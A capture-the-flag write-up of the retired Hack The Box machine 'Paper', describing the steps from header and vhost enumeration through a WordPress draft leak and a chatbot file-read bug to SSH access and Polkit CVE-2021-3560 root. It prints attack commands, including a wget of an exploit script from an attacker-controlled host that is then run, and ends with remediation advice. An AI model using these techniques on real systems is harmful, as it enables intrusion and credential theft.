# HackTheBox — Paper

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux (CentOS)
**Target IP:** 10.10.11.143 *(HTB-assigned, changes per instance)*
**Hostnames:** `office.paper`, `chat.office.paper`
**Skills:** HTTP header/vhost enumeration, WordPress unauthenticated draft disclosure, Rocket.Chat bot abuse (LFI), credential hunting, Polkit privilege escalation (CVE-2021-3560)

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Paper is an easy-rated Linux machine themed around *The Office*. A non-standard HTTP response header leaks an internal hostname, revealing a WordPress site. An unauthenticated information disclosure bug in WordPress core allows viewing unpublished draft posts, one of which leaks a secret registration link for an internal Rocket.Chat instance. A chatbot in that instance can be abused for local file inclusion, leaking plaintext credentials that are valid for SSH. Root is obtained via a known local privilege escalation vulnerability in Polkit.

## Enumeration

### Nmap

```
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

Visiting ports 80 and 443 directly returned nothing of obvious interest. Intercepting the request/response in Burp Suite revealed a non-standard HTTP response header (`X-Backend-Server`) leaking an internal hostname: **`office.paper`**. This was added to `/etc/hosts`.

### Subdomain Enumeration

Visiting `office.paper` revealed a WordPress site. Virtual-host/subdomain fuzzing with `ffuf` turned up a second hostname:

```bash
ffuf -u http://office.paper/ -H "Host: FUZZ.office.paper" -w /opt/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -c -fs 199691
```

This revealed **`chat.office.paper`**, which was also added to `/etc/hosts`.

## Initial Access

### WordPress Unauthenticated Draft Disclosure

Fingerprinting the WordPress install (via `wpscan` and the page footer) identified the version as **5.2.3**. This version is affected by a known information disclosure vulnerability (fixed in WordPress core commit `f82ed75`) that allows viewing unpublished draft/private posts without authentication, simply by requesting:

```
http://office.paper/?static=1
```

```bash
wpscan --url http://office.paper
```

Browsing the exposed drafts revealed a post containing a secret registration link for the company's internal chat system:

```
http://chat.office.paper/register/[REDACTED-TOKEN]
```

### Rocket.Chat — LFI via the "Recyclops" Bot

Following the registration link allowed creating a new account on the Rocket.Chat instance at `chat.office.paper`. Inside the general channel, a bot named **Recyclops** (set up by the user `dwight`) could be interacted with to list directories and read file contents on the host:

```
recyclops list <directory>
recyclops file <file_path>
```

This functionality amounts to an unauthenticated/low-privilege local file inclusion (LFI) primitive. Using it to browse the filesystem around the bot's own working directory, a `.env` file belonging to the underlying Hubot framework was located and read:

```
../hubot/.env
```

This file contained a plaintext credential:

```
[REDACTED PASSWORD]
```

### Credential Validation → SSH Access

The recovered password was tested against the known username `dwight` using CrackMapExec:

```bash
crackmapexec ssh 10.10.11.143 -u dwight -p '[REDACTED PASSWORD]'
```

The credentials were valid, and SSH access was obtained:

```bash
ssh dwight@10.10.11.143
```

`user.txt` was retrieved from `dwight`'s home directory.

## Privilege Escalation

Uploading and running **Linux Exploit Suggester** (served from a local Python web server) flagged the host as vulnerable to several known kernel/service CVEs. Among them, the standout was a **Polkit** local privilege escalation vulnerability — **CVE-2021-3560** — affecting the installed `polkit` version, which allows an unprivileged local user to trick `polkit`'s D-Bus authentication handling into treating a request as coming from a non-existent, highly-privileged process, bypassing authorization checks entirely (e.g. to create a new user with administrative rights).

### Exploitation

A public proof-of-concept for CVE-2021-3560 was downloaded and transferred to the target via a Python web server:

```bash
# attacker
python3 -m http.server 80
# victim
wget http://<attacker-ip>/poc.sh
chmod +x poc.sh
./poc.sh
```

Running the exploit created a new local user with full sudo privileges:

```
username : secnigma
password : [REDACTED]
```

Switching to that user and confirming sudo rights:

```bash
su - secnigma
sudo -l
```

With `(ALL) ALL` sudo rights confirmed, a root shell was obtained directly:

```bash
sudo bash
```

`root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Hostname leak via response header | A non-standard `X-Backend-Server` header exposed an internal hostname | Strip internal/debug headers from production responses |
| WordPress draft disclosure | Outdated WordPress core (5.2.3) vulnerable to a known unauthenticated information disclosure bug | Keep WordPress core, themes, and plugins patched; restrict `?static=1`-style parameters where custom theme code mishandles post status |
| Secrets in draft content | A secret chat-registration URL was stored in an unpublished (but still reachable) draft post | Never rely on "unpublished" status as a security boundary; store secrets and invite links outside of CMS content entirely |
| Chatbot LFI | The Recyclops bot's file-reading feature allowed browsing and reading arbitrary files with no path restriction | Strictly validate and sandbox any file-access functionality exposed through a chatbot or similar interface; apply allow-lists rather than trusting user-supplied paths |
| Plaintext credentials in `.env` | Service credentials stored unencrypted in an environment file readable via the LFI bug | Restrict file permissions on `.env`/secret files; use a secrets manager where possible |
| CVE-2021-3560 (Polkit LPE) | Outdated, vulnerable `polkit` package installed | Patch `polkit` to a fixed version; monitor for and promptly apply security advisories on core system services |

## Tools Used

- `nmap` — port/service scanning
- Burp Suite — response header inspection
- `ffuf` — virtual host/subdomain enumeration
- `wpscan` — WordPress fingerprinting
- Rocket.Chat (via browser) — chatbot interaction and LFI exploitation
- `crackmapexec` — credential validation against SSH
- `ssh` — remote access
- Linux Exploit Suggester — privilege escalation vector identification
- CVE-2021-3560 PoC — Polkit privilege escalation
